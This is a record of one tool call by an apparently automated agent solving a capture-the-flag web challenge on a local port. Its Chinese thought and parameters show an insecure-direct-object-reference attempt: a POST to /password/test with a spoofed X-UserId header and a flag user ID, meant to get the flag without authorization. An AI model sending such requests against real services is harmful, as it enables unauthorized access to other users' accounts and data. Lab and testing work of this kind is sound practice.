# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 向/test路径POST flag用户ID尝试越权获取flag

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 观察响应是否包含flag或非302状态","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"headers":"X-UserId: 10052\nContent-Type: application/x-www-form-urlencoded","method":"POST","post-params":"username=flag\u0026password=test\u0026user_id=10052","redirect-times":0,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:32784/password/test"},"human_readable_thought":"向/test路径POST flag用户ID尝试越权获取flag","identifier":"idor_post_to_test_path_with_flag_id","next_movements":[{"id":"single_request_password_test","op":"doing"}]}
```

